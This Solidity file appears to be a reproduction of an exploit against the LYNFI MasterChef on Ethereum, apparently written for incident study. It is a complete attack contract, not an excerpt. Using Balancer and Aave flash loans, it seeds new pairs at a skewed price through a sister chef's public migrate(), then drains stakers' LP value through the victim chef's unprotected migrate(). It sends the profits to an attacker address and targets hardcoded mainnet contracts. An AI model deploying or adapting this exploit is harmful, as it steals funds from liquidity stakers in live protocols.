// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

// Playground reproduction of the 2026-12-24 LYNFI incident (Ethereum).
// Same calls as the Foundry suite, with no cheats: the attack starts from 0.00002 ETH
// (msg.value) and public flash loans (Balancer, Aave V3) supply the rest, so the
// ETH/USDT/UNI left at the end is the profit.
//
// The LYNFI MasterChef is a SushiSwap MasterChef fork whose migrate(pid) has no
// onlyOwner. It hands the chef's whole LP balance of a pool to the migrator, which
// burns the Uniswap V2 LP and mints LP of the same pair in a NEW factory, and the chef
// only checks that the LP amount it holds afterwards equals the amount it held before.
// The new factory's pairs did not exist yet, and whoever makes a pair's first mint sets
// its price. The new factory lets only its own migrator() make that first mint — but
// that migrator belongs to a SISTER MasterChef whose migrate(pid) is public too and
// whose pools 0 and 1 are the same two Uniswap V2 pairs. The attacker seeds both new
// pairs at a skewed price through the sister chef, then migrates the victim chef into
// them: the stakers' LP is burned at market price and re-minted into the skewed pair,
// where about half of its value counts for nothing and is shared with the attacker.

interface ILYNFIToken {
    function balanceOf(address account) external view returns (uint256);
    // Declared without a return value so the same interface fits USDT, which returns nothing.
    function transfer(address to, uint256 amount) external;
    function approve(address spender, uint256 amount) external;
}

interface ILYNFIWETH is ILYNFIToken {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

interface ILYNFIPair is ILYNFIToken {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function totalSupply() external view returns (uint256);
    function kLast() external view returns (uint256);
    function mint(address to) external returns (uint256 liquidity);
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
}

interface ILYNFIFactory {
    function getPair(address tokenA, address tokenB) external view returns (address);
}

interface ILYNFIMasterChef {
    function migrate(uint256 pid) external;
}

interface ILYNFIRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface ILYNFIBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

interface ILYNFIAavePool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    ILYNFIWETH constant WETH = ILYNFIWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    ILYNFIToken constant USDT = ILYNFIToken(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    ILYNFIToken constant UNI = ILYNFIToken(0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984);
    ILYNFIPair constant UNI_WETH = ILYNFIPair(0xd3d2E2692501A5c9Ca623199D38826e513033a17); // pool 1, token0 = UNI
    ILYNFIPair constant WETH_USDT = ILYNFIPair(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852); // pool 0, token0 = WETH
    ILYNFIMasterChef constant VICTIM_CHEF = ILYNFIMasterChef(0xDF8b5A14E222ce0E3B8b83c4fEa40fecD1F8Ae2B);
    ILYNFIMasterChef constant SISTER_CHEF = ILYNFIMasterChef(0x334fDe531317EF4020bCAA35Cf744B9c8316FA21);
    ILYNFIFactory constant NEW_FACTORY = ILYNFIFactory(0xD2bDcdc8bCe4Bd45bfC5A3Dfa6543f5767823a73);
    ILYNFIRouter constant ROUTER = ILYNFIRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    ILYNFIBalancerVault constant BALANCER = ILYNFIBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    ILYNFIAavePool constant AAVE = ILYNFIAavePool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);

    // The attacker's liquidity in each new pair, as a multiple of the chef's LP amount. The larger the multiple, the
    // finer the steps in which the LP minted to the chef can be tuned to hit its old LP amount exactly.
    uint256 constant UNI_WETH_MULTIPLE = 30;
    uint256 constant WETH_USDT_MULTIPLE = 125;

    ILYNFIPair newUniWeth;
    ILYNFIPair newWethUsdt;
    uint256 uniIn;
    uint256 wethInUniPair;
    uint256 wethIn;
    uint256 usdtIn;

    function run() external payable {
        // Step 1: dust of all three tokens, from the 0.00002 ETH the attack starts with.
        WETH.deposit{value: msg.value}();
        WETH.approve(address(ROUTER), type(uint256).max);
        _swap(address(WETH), address(UNI), 1 gwei, 0);
        _swap(address(WETH), address(USDT), 2 gwei, 0);

        // Step 2: create both pairs in the new factory through the sister MasterChef, at a price of our choosing.
        newUniWeth = _seedNewPair(UNI_WETH, 1);
        newWethUsdt = _seedNewPair(WETH_USDT, 0);

        // Steps 3-5: size the liquidity, flash-borrow it, migrate the victim chef in, and keep the surplus.
        (uniIn, wethInUniPair) = _liquidityFor(UNI_WETH, newUniWeth, UNI_WETH_MULTIPLE);
        (wethIn, usdtIn) = _liquidityFor(WETH_USDT, newWethUsdt, WETH_USDT_MULTIPLE);
        address[] memory tokens = new address[](2);
        uint256[] memory amounts = new uint256[](2);
        tokens[0] = address(WETH);
        tokens[1] = address(USDT);
        amounts[0] = wethInUniPair + wethIn;
        amounts[1] = usdtIn;
        BALANCER.flashLoan(address(this), tokens, amounts, "");

        // Send everything to the attacker. Only the unwrapped WETH is sent as ETH.
        uint256 wethOut = WETH.balanceOf(address(this));
        WETH.withdraw(wethOut);
        UNI.transfer(ATTACKER, UNI.balanceOf(address(this)));
        USDT.transfer(ATTACKER, USDT.balanceOf(address(this)));
        (bool ok,) = ATTACKER.call{value: wethOut}("");
        require(ok, "ETH transfer failed");
    }

    // Balancer V2 flash loan callback (no fee): borrow the UNI from Aave on top, then repay Balancer.
    function receiveFlashLoan(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata,
        bytes calldata
    ) external {
        require(msg.sender == address(BALANCER), "only Balancer");
        address[] memory assets = new address[](1);
        uint256[] memory loan = new uint256[](1);
        assets[0] = address(UNI);
        loan[0] = uniIn;
        AAVE.flashLoan(address(this), assets, loan, new uint256[](1), address(this), "", 0);
        WETH.transfer(address(BALANCER), amounts[0]);
        USDT.transfer(address(BALANCER), amounts[1]);
    }

    // Aave V3 flash loan callback.
    function executeOperation(
        address[] calldata,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "only Aave");

        // Step 4 and 5 for pool 1 (UNI/WETH), then pool 0 (WETH/USDT).
        _migrateVictimInto(newUniWeth, 1, UNI, uniIn, WETH, wethInUniPair);
        _migrateVictimInto(newWethUsdt, 0, WETH, wethIn, USDT, usdtIn);

        // The UNI that came back covers the loan but not Aave's 0.05% premium: buy the difference with a 3% margin.
        uint256 owed = amounts[0] + premiums[0];
        uint256 missing = owed - UNI.balanceOf(address(this));
        (uint256 reserveUni, uint256 reserveWeth,) = UNI_WETH.getReserves();
        uint256 wethForMissing = reserveWeth * missing * 1000 / ((reserveUni - missing) * 997) + 1;
        _swap(address(WETH), address(UNI), (wethForMissing * 103 + 99) / 100, missing);
        UNI.approve(address(AAVE), owed);
        return true;
    }

    // Mints dust LP of a Uniswap V2 pair and has the SISTER MasterChef migrate it, which creates the pair in the new
    // factory and makes its first mint. The dust is 2 wei of token1 plus the least token0 that mints the same LP;
    // burning it returns only 1 wei of token1, so the new pair starts with token1 at about twice its market price.
    function _seedNewPair(ILYNFIPair oldPair, uint256 sisterPid) internal returns (ILYNFIPair newPair) {
        (uint256 reserve0, uint256 reserve1,) = oldPair.getReserves();
        uint256 supply = oldPair.totalSupply();
        uint256 rootK = _sqrt(reserve0 * reserve1);
        uint256 rootKLast = _sqrt(oldPair.kLast());
        if (rootK > rootKLast) supply += supply * (rootK - rootKLast) / (rootK * 5 + rootKLast);

        uint256 liquidity = 2 * supply / reserve1;
        ILYNFIToken(oldPair.token0()).transfer(address(oldPair), (liquidity * reserve0 + supply - 1) / supply);
        ILYNFIToken(oldPair.token1()).transfer(address(oldPair), 2);
        oldPair.transfer(address(SISTER_CHEF), oldPair.mint(address(this)));
        SISTER_CHEF.migrate(sisterPid);
        newPair = ILYNFIPair(NEW_FACTORY.getPair(oldPair.token0(), oldPair.token1()));
    }

    // Liquidity to add to `newPair` so that the victim's migration mints exactly the LP amount the chef holds now.
    function _liquidityFor(ILYNFIPair oldPair, ILYNFIPair newPair, uint256 multiple)
        internal
        view
        returns (uint256 amount0, uint256 amount1)
    {
        uint256 victimLp = oldPair.balanceOf(address(VICTIM_CHEF));
        (uint256 oldReserve0,,) = oldPair.getReserves();
        uint256 victim0 = victimLp * oldReserve0 / oldPair.totalSupply();

        (uint256 reserve0, uint256 reserve1,) = newPair.getReserves();
        uint256 supply = newPair.totalSupply();
        amount1 = (multiple * victimLp - supply) * reserve1 / supply;
        uint256 supplyAfter = supply + amount1 * supply / reserve1;
        amount0 = victim0 * supplyAfter / (victimLp + 1) + 1 - reserve0;
    }

    function _migrateVictimInto(
        ILYNFIPair newPair,
        uint256 pid,
        ILYNFIToken token0,
        uint256 amount0,
        ILYNFIToken token1,
        uint256 amount1
    ) internal {
        token0.transfer(address(newPair), amount0);
        token1.transfer(address(newPair), amount1);
        uint256 liquidity = newPair.mint(address(this));
        // VULN: migrate(pid) is public and only checks the chef ends with its old LP amount. The stakers' LP is burned
        //       at market price and re-minted into the attacker's skewed pair, where half its value is forfeited.
        VICTIM_CHEF.migrate(pid);
        newPair.transfer(address(newPair), liquidity);
        newPair.burn(address(this));
    }

    function _swap(address from, address to, uint256 amountIn, uint256 minOut) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amountIn, minOut, path, address(this), block.timestamp);
    }

    // Same integer square root as UniswapV2's Math.sqrt.
    function _sqrt(uint256 y) internal pure returns (uint256 z) {
        if (y > 3) {
            z = y;
            uint256 x = y / 2 + 1;
            while (x < z) {
                z = x;
                x = (y / x + x) / 2;
            }
        } else if (y != 0) {
            z = 1;
        }
    }

    receive() external payable {}
}
